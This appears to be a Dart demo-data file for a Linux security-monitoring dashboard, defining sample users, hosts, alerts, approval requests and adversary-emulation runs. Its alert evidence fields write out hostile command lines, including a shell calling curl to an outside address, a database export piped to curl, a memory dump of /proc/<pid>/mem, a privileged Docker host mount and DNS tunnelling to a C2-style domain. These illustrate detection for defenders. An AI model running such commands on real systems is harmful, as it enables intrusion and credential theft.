// Built-in demo dataset. It follows the same scenario as the GhostTrace
// platform: Linux hosts monitored by eBPF sensors, alerts raised by Falco
// rules and ML detectors, and response actions that need approval.

import 'dart:math';

import '../models/models.dart';

DateTime _ago(int minutes) =>
    DateTime.now().subtract(Duration(minutes: minutes));

List<AppUser> buildUsers() => const [
      AppUser(
        name: 'Jamshaid Fareed',
        email: 'jamshaid@ghosttrace.local',
        password: 'lead123',
        role: UserRole.securityLead,
      ),
      AppUser(
        name: 'Faizan Ikram',
        email: 'faizan@ghosttrace.local',
        password: 'analyst123',
        role: UserRole.socAnalyst,
      ),
      AppUser(
        name: 'Demo Engineer',
        email: 'engineer@ghosttrace.local',
        password: 'engineer123',
        role: UserRole.platformEngineer,
      ),
    ];

List<MonitoredHost> buildHosts() {
  // Hosts with a story: (hostname, role, risk history, isolated)
  final special = <String, List<int>>{
    'db-core-02': [24, 28, 33, 41, 52, 61, 66, 72],
    'api-core-02': [18, 22, 30, 38, 47, 55, 60, 64],
    'web-gw-02': [14, 16, 21, 29, 36, 48, 57, 63],
    'ci-runner-02': [20, 24, 29, 35, 44, 49, 55, 58],
    'k8s-node-04': [22, 25, 31, 38, 44, 50, 54, 55],
    'file-srv-02': [19, 22, 35, 52, 70, 84, 90, 91],
    'ci-runner-03': [21, 26, 40, 58, 72, 83, 87, 88],
  };
  final isolated = {'file-srv-02', 'ci-runner-03'};

  final rows = <List<String>>[
    ['web-gw-01', 'Web Gateway', '10.20.1.11'],
    ['web-gw-02', 'Web Gateway', '10.20.1.12'],
    ['api-core-01', 'API Server', '10.20.2.21'],
    ['api-core-02', 'API Server', '10.20.2.22'],
    ['db-core-01', 'Database', '10.20.3.31'],
    ['db-core-02', 'Database', '10.20.3.32'],
    ['db-replica-01', 'Database Replica', '10.20.3.41'],
    ['auth-svc-01', 'Auth Server', '10.20.4.51'],
    ['k8s-node-01', 'Kubernetes Node', '10.20.5.61'],
    ['k8s-node-02', 'Kubernetes Node', '10.20.5.62'],
    ['k8s-node-03', 'Kubernetes Node', '10.20.5.63'],
    ['k8s-node-04', 'Kubernetes Node', '10.20.5.64'],
    ['k8s-node-05', 'Kubernetes Node', '10.20.5.65'],
    ['k8s-node-06', 'Kubernetes Node', '10.20.5.66'],
    ['ci-runner-01', 'CI Runner', '10.20.6.71'],
    ['ci-runner-02', 'CI Runner', '10.20.6.72'],
    ['ci-runner-03', 'CI Runner', '10.20.6.73'],
    ['file-srv-01', 'File Server', '10.20.7.81'],
    ['file-srv-02', 'File Server', '10.20.7.82'],
    ['bastion-01', 'Bastion', '10.20.0.5'],
    ['kafka-01', 'Message Broker', '10.20.8.91'],
    ['kafka-02', 'Message Broker', '10.20.8.92'],
    ['search-01', 'OpenSearch Node', '10.20.9.101'],
    ['ml-infer-01', 'Detection Worker', '10.20.9.111'],
  ];

  final random = Random(7); // fixed seed: the demo looks the same every time
  final hosts = <MonitoredHost>[];
  for (var i = 0; i < rows.length; i++) {
    final name = rows[i][0];
    List<int> history;
    if (special.containsKey(name)) {
      history = List<int>.from(special[name]!);
    } else {
      final base = 8 + random.nextInt(20);
      history = List.generate(8, (_) => base + random.nextInt(9) - 4);
    }
    hosts.add(MonitoredHost(
      id: 'H-${(i + 1).toString().padLeft(2, '0')}',
      hostname: name,
      role: rows[i][1],
      os: 'Ubuntu 24.04 LTS',
      ip: rows[i][2],
      riskHistory: history,
      isolated: isolated.contains(name),
    ));
  }
  return hosts;
}

String _hostId(String hostname) {
  final names = buildHosts().map((h) => h.hostname).toList();
  final index = names.indexOf(hostname);
  return 'H-${(index + 1).toString().padLeft(2, '0')}';
}

List<Evidence> _evidence(
    String process, String user, String cmd, int pid, String parent) {
  return [
    Evidence('Process', process),
    Evidence('User', user),
    Evidence('Command line', cmd),
    Evidence('PID', '$pid'),
    Evidence('Parent', parent),
  ];
}

List<SecurityAlert> buildAlerts() {
  return [
    SecurityAlert(
      id: 'GT-2047',
      title: 'Mass file rename with high-entropy writes',
      description:
          'The autoencoder flagged a burst of file renames and high-entropy '
          'writes across the shared volume, a pattern that matches '
          'ransomware encryption.',
      severity: Severity.critical,
      source: DetectionSource.autoencoder,
      mitreId: 'T1486',
      mitreName: 'Data Encrypted for Impact',
      hostId: _hostId('file-srv-02'),
      confidence: 0.97,
      evidence: _evidence('python3', 'svc-backup',
          'python3 /tmp/.sync/run.py --dir /srv/share', 21874, 'cron'),
      raisedAt: _ago(46),
    ),
    SecurityAlert(
      id: 'GT-2046',
      title: 'Credential material read from process memory',
      description:
          'A Falco rule detected a process reading /proc/<pid>/mem of the '
          'CI agent, which is a common way to dump secrets from memory.',
      severity: Severity.critical,
      source: DetectionSource.falco,
      mitreId: 'T1003.007',
      mitreName: 'Proc Filesystem',
      hostId: _hostId('ci-runner-03'),
      confidence: 0.94,
      evidence: _evidence(
          'dd', 'runner', 'dd if=/proc/3320/mem bs=1M', 30211, 'bash'),
      raisedAt: _ago(58),
      status: AlertStatus.escalated,
      note: 'Escalated for host isolation.',
    ),
    SecurityAlert(
      id: 'GT-2045',
      title: 'Shell spawned inside web container',
      description: 'An interactive shell started inside the gateway container. '
          'This container normally runs only the web server process.',
      severity: Severity.high,
      source: DetectionSource.falco,
      mitreId: 'T1059.004',
      mitreName: 'Unix Shell',
      hostId: _hostId('web-gw-02'),
      confidence: 0.88,
      evidence: _evidence('sh', 'www-data',
          'sh -c "id; uname -a; curl -s 198.51.100.23"', 4412, 'nginx'),
      raisedAt: _ago(31),
    ),
    SecurityAlert(
      id: 'GT-2044',
      title: 'Unexpected outbound connection to a rare destination',
      description: 'Isolation Forest scored this connection as an outlier: the '
          'destination has never been contacted by this API tier.',
      severity: Severity.high,
      source: DetectionSource.isolationForest,
      mitreId: 'T1071.001',
      mitreName: 'Web Protocols',
      hostId: _hostId('api-core-02'),
      confidence: 0.81,
      evidence: _evidence('node', 'api',
          'node worker.js (dst 203.0.113.77:443)', 9031, 'systemd'),
      raisedAt: _ago(40),
    ),
    SecurityAlert(
      id: 'GT-2043',
      title: 'Unusual syscall sequence after login',
      description: 'The LSTM model saw a syscall order that is rare for this '
          'database service account right after an interactive login.',
      severity: Severity.high,
      source: DetectionSource.lstm,
      mitreId: 'T1078',
      mitreName: 'Valid Accounts',
      hostId: _hostId('db-core-02'),
      confidence: 0.79,
      evidence: _evidence('psql', 'postgres',
          'psql -c "COPY users TO PROGRAM \'curl ...\'"', 7260, 'sshd'),
      raisedAt: _ago(22),
    ),
    SecurityAlert(
      id: 'GT-2042',
      title: 'eBPF program loaded by a non-system user',
      description:
          'A bpf() syscall loaded a new program from a user that is not '
          'part of the approved observability tooling.',
      severity: Severity.high,
      source: DetectionSource.falco,
      mitreId: 'T1014',
      mitreName: 'Rootkit',
      hostId: _hostId('k8s-node-04'),
      confidence: 0.76,
      evidence: _evidence('bpftool', 'ubuntu',
          'bpftool prog load hook.o /sys/fs/bpf/hook', 15540, 'bash'),
      raisedAt: _ago(75),
    ),
    SecurityAlert(
      id: 'GT-2041',
      title: 'SUID binary executed from /tmp',
      description: 'A binary with the setuid bit set was executed from a '
          'world-writable directory.',
      severity: Severity.medium,
      source: DetectionSource.falco,
      mitreId: 'T1548.001',
      mitreName: 'Setuid and Setgid',
      hostId: _hostId('ci-runner-02'),
      confidence: 0.69,
      evidence:
          _evidence('helper', 'runner', '/tmp/helper --elevate', 28813, 'bash'),
      raisedAt: _ago(112),
      status: AlertStatus.acknowledged,
      note: 'Checking the build job that created the file.',
    ),
    SecurityAlert(
      id: 'GT-2040',
      title: 'Write below /etc outside the patch window',
      description: 'A package manager modified files below /etc outside the '
          'approved maintenance window.',
      severity: Severity.medium,
      source: DetectionSource.falco,
      mitreId: 'T1543',
      mitreName: 'Create or Modify System Process',
      hostId: _hostId('api-core-01'),
      confidence: 0.61,
      evidence: _evidence(
          'apt', 'root', 'apt install -y netcat-openbsd', 11902, 'sudo'),
      raisedAt: _ago(140),
    ),
    SecurityAlert(
      id: 'GT-2039',
      title: 'Anomalous process tree depth',
      description:
          'Isolation Forest saw a process tree that is deeper than usual '
          'for this node. Matches a known debugging session.',
      severity: Severity.medium,
      source: DetectionSource.isolationForest,
      mitreId: 'T1055',
      mitreName: 'Process Injection',
      hostId: _hostId('k8s-node-02'),
      confidence: 0.58,
      evidence: _evidence('gdb', 'sre-oncall', 'gdb -p 5521', 5530, 'bash'),
      raisedAt: _ago(190),
      status: AlertStatus.falsePositive,
      note: 'Authorised debugging session by on-call SRE.',
    ),
    SecurityAlert(
      id: 'GT-2038',
      title: 'Repeated failed SSH logins',
      description:
          'More than 40 failed SSH logins from a single address within '
          'five minutes.',
      severity: Severity.low,
      source: DetectionSource.falco,
      mitreId: 'T1110',
      mitreName: 'Brute Force',
      hostId: _hostId('bastion-01'),
      confidence: 0.52,
      evidence: _evidence(
          'sshd', 'root', 'sshd: invalid user admin [priv]', 802, 'systemd'),
      raisedAt: _ago(230),
      status: AlertStatus.acknowledged,
      note: 'Source address added to the block list.',
    ),
    SecurityAlert(
      id: 'GT-2037',
      title: 'New kernel module loaded',
      description: 'A kernel module that is not in the approved baseline was '
          'loaded with insmod.',
      severity: Severity.low,
      source: DetectionSource.falco,
      mitreId: 'T1547.006',
      mitreName: 'Kernel Modules and Extensions',
      hostId: _hostId('k8s-node-05'),
      confidence: 0.47,
      evidence:
          _evidence('insmod', 'root', 'insmod /tmp/net_hook.ko', 17740, 'bash'),
      raisedAt: _ago(260),
    ),
    SecurityAlert(
      id: 'GT-2036',
      title: 'Chained discovery commands',
      description:
          'The LLM reasoner linked several small discovery commands into '
          'one reconnaissance sequence.',
      severity: Severity.medium,
      source: DetectionSource.llm,
      mitreId: 'T1082',
      mitreName: 'System Information Discovery',
      hostId: _hostId('api-core-02'),
      confidence: 0.66,
      evidence: _evidence(
          'bash', 'api', 'uname -a; cat /etc/os-release; ip a', 9102, 'node'),
      raisedAt: _ago(300),
    ),
  ];
}

/// Alerts that "arrive" during the demo, one per live sync.
List<SecurityAlert> buildIncomingAlerts() {
  return [
    SecurityAlert(
      id: 'GT-2048',
      title: 'Container escape attempt via Docker socket',
      description: 'A container process opened the mounted Docker socket and '
          'started a privileged container.',
      severity: Severity.high,
      source: DetectionSource.falco,
      mitreId: 'T1611',
      mitreName: 'Escape to Host',
      hostId: _hostId('k8s-node-04'),
      confidence: 0.91,
      evidence: _evidence('docker', 'root',
          'docker run --privileged -v /:/host alpine', 18022, 'sh'),
      raisedAt: DateTime.now(),
    ),
    SecurityAlert(
      id: 'GT-2049',
      title: 'DNS tunnelling pattern',
      description:
          'The autoencoder found long, high-entropy DNS names sent at a '
          'steady rate to a single domain.',
      severity: Severity.medium,
      source: DetectionSource.autoencoder,
      mitreId: 'T1071.004',
      mitreName: 'DNS',
      hostId: _hostId('web-gw-01'),
      confidence: 0.72,
      evidence: _evidence(
          'dig', 'www-data', 'dig a9f3k2x1.t.example-c2.net TXT', 6128, 'sh'),
      raisedAt: DateTime.now(),
    ),
    SecurityAlert(
      id: 'GT-2050',
      title: 'Lateral movement over SSH with a service key',
      description:
          'A service key that is only used by the CI system was used to '
          'open an SSH session to a database host.',
      severity: Severity.high,
      source: DetectionSource.lstm,
      mitreId: 'T1021.004',
      mitreName: 'SSH',
      hostId: _hostId('db-core-01'),
      confidence: 0.84,
      evidence: _evidence(
          'ssh', 'svc-ci', 'ssh -i /var/lib/ci/key db-core-01', 24210, 'bash'),
      raisedAt: DateTime.now(),
    ),
  ];
}

List<ApprovalRequest> buildApprovals() {
  return [
    ApprovalRequest(
      id: 'AR-305',
      type: ResponseType.isolateHost,
      hostId: _hostId('db-core-02'),
      requestedBy: 'Governance Agent',
      reason: 'Risk score 72 and rising. LSTM flagged a rare syscall '
          'sequence after an interactive login.',
      requestedAt: _ago(18),
    ),
    ApprovalRequest(
      id: 'AR-304',
      type: ResponseType.killProcess,
      hostId: _hostId('web-gw-02'),
      requestedBy: 'Governance Agent',
      reason: 'Shell process tree spawned by the web server. Kill the '
          'tree and keep the host online.',
      requestedAt: _ago(27),
    ),
    ApprovalRequest(
      id: 'AR-303',
      type: ResponseType.blockEgress,
      hostId: _hostId('api-core-02'),
      requestedBy: 'Faizan Ikram',
      reason: 'Connection to a rare external address. Block outbound '
          'traffic except the internal subnet.',
      requestedAt: _ago(35),
    ),
    ApprovalRequest(
      id: 'AR-302',
      type: ResponseType.revokeCredentials,
      hostId: _hostId('ci-runner-03'),
      requestedBy: 'Governance Agent',
      reason: 'Credential material read from process memory on the '
          'runner.',
      requestedAt: _ago(54),
      status: ApprovalStatus.approved,
      decidedBy: 'Jamshaid Fareed',
      decisionNote: 'Rotate all runner tokens.',
      decidedAt: _ago(50),
    ),
    ApprovalRequest(
      id: 'AR-301',
      type: ResponseType.isolateHost,
      hostId: _hostId('file-srv-02'),
      requestedBy: 'Governance Agent',
      reason: 'Ransomware-like encryption pattern with 0.97 confidence.',
      requestedAt: _ago(44),
      status: ApprovalStatus.approved,
      decidedBy: 'Jamshaid Fareed',
      decisionNote: 'Confirmed with the file server owner.',
      decidedAt: _ago(41),
    ),
    ApprovalRequest(
      id: 'AR-300',
      type: ResponseType.isolateHost,
      hostId: _hostId('k8s-node-02'),
      requestedBy: 'Governance Agent',
      reason: 'Anomalous process tree depth on the node.',
      requestedAt: _ago(195),
      status: ApprovalStatus.rejected,
      decidedBy: 'Jamshaid Fareed',
      decisionNote: 'False positive. Authorised debugging session.',
      decidedAt: _ago(188),
    ),
  ];
}

List<EmulationRun> buildEmulationRuns() {
  return const [
    EmulationRun(
      id: 'ER-12',
      name: 'Discovery and credential access',
      profile: 'Adversary profile: Stonefish',
      finishedAgo: '2 h ago',
      techniques: [
        EmulatedTechnique(
            'T1082', 'System Information Discovery', true, 'LLM reasoner'),
        EmulatedTechnique(
            'T1083', 'File and Directory Discovery', true, 'Isolation Forest'),
        EmulatedTechnique('T1059.004', 'Unix Shell', true, 'Falco rule'),
        EmulatedTechnique('T1003.007', 'Proc Filesystem', true, 'Falco rule'),
        EmulatedTechnique('T1552.001', 'Credentials In Files', false),
      ],
    ),
    EmulationRun(
      id: 'ER-11',
      name: 'Persistence and privilege escalation',
      profile: 'Adversary profile: Moonlit',
      finishedAgo: '1 day ago',
      techniques: [
        EmulatedTechnique('T1548.001', 'Setuid and Setgid', true, 'Falco rule'),
        EmulatedTechnique('T1543.002', 'Systemd Service', true, 'Falco rule'),
        EmulatedTechnique('T1547.006', 'Kernel Modules', true, 'Falco rule'),
        EmulatedTechnique('T1014', 'Rootkit', true, 'LSTM sequence model'),
        EmulatedTechnique('T1053.003', 'Cron', false),
        EmulatedTechnique('T1136.001', 'Local Account', false),
      ],
    ),
    EmulationRun(
      id: 'ER-10',
      name: 'Lateral movement',
      profile: 'Adversary profile: Stonefish',
      finishedAgo: '2 days ago',
      techniques: [
        EmulatedTechnique('T1021.004', 'SSH', true, 'LSTM sequence model'),
        EmulatedTechnique(
            'T1570', 'Lateral Tool Transfer', true, 'Isolation Forest'),
        EmulatedTechnique(
            'T1078', 'Valid Accounts', true, 'LSTM sequence model'),
        EmulatedTechnique('T1090', 'Proxy', false),
      ],
    ),
    EmulationRun(
      id: 'ER-09',
      name: 'Ransomware impact simulation',
      profile: 'Adversary profile: Ironclad',
      finishedAgo: '4 days ago',
      techniques: [
        EmulatedTechnique(
            'T1486', 'Data Encrypted for Impact', true, 'Autoencoder'),
        EmulatedTechnique('T1485', 'Data Destruction', true, 'Autoencoder'),
        EmulatedTechnique(
            'T1490', 'Inhibit System Recovery', true, 'Falco rule'),
        EmulatedTechnique('T1489', 'Service Stop', true, 'Falco rule'),
        EmulatedTechnique('T1565', 'Data Manipulation', false),
      ],
    ),
  ];
}

List<PipelineStage> buildPipeline() {
  return [
    PipelineStage(
      name: 'eBPF sensors',
      detail: 'Kernel telemetry on every host',
      value: '24 / 24 online',
    ),
    PipelineStage(
      name: 'Falco and Tetragon',
      detail: 'Rule matching and runtime events',
      value: '1,842 events/s',
    ),
    PipelineStage(
      name: 'Kafka',
      detail: 'Event streaming between stages',
      value: 'Lag 118 msgs',
    ),
    PipelineStage(
      name: 'Detection agents',
      detail: 'Four ML and LLM detectors',
      value: '412 ms latency',
    ),
    PipelineStage(
      name: 'OpenSearch',
      detail: 'Indexed evidence and audit trail',
      value: 'Ingest OK',
    ),
  ];
}
